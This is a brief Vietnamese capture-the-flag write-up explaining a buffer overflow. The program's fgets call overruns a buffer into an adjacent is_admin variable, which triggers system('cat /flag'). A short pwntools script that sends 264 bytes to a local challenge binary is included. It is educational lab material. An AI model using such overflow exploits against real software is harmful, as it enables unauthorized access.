# Phân tích code 

<img width="695" height="220" alt="image" src="https://github.com/user-attachments/assets/8041f38b-ad70-44e0-9c33-f1be1c0d2aa9" />

Chương trình có lỗ hổng *buffer overflow* tại lệnh `fgets` cho phép nhập đến khi gặp Enter.

## Mục tiêu

Lệnh `system` gọi 'cat /flag' khi biến is_admin khác NULL.

<img width="930" height="412" alt="image" src="https://github.com/user-attachments/assets/ba1048c0-f889-462e-ad68-e4ea3086e532" />

Nằm ngay dưới biến buf mà người dùng nhập chính là biến is_admin.

Nếu nhập tràn đủ BYTE xuống is_admin thì thỏa điều kiện if và gọi được lệnh 'cat /flag'.

offset:

<img width="485" height="86" alt="image" src="https://github.com/user-attachments/assets/aa77a1fb-e476-474d-8a4e-654cf4dcd69d" />


# Script python

    #!/usr/bin/env python3
    from pwn import *
    context.binary=exe=ELF('./main_patched',checksec=False)
    p=process(exe.path)
    
    p.sendlineafter(b'Input:',b'A'*264 )  
    
    p.interactive()
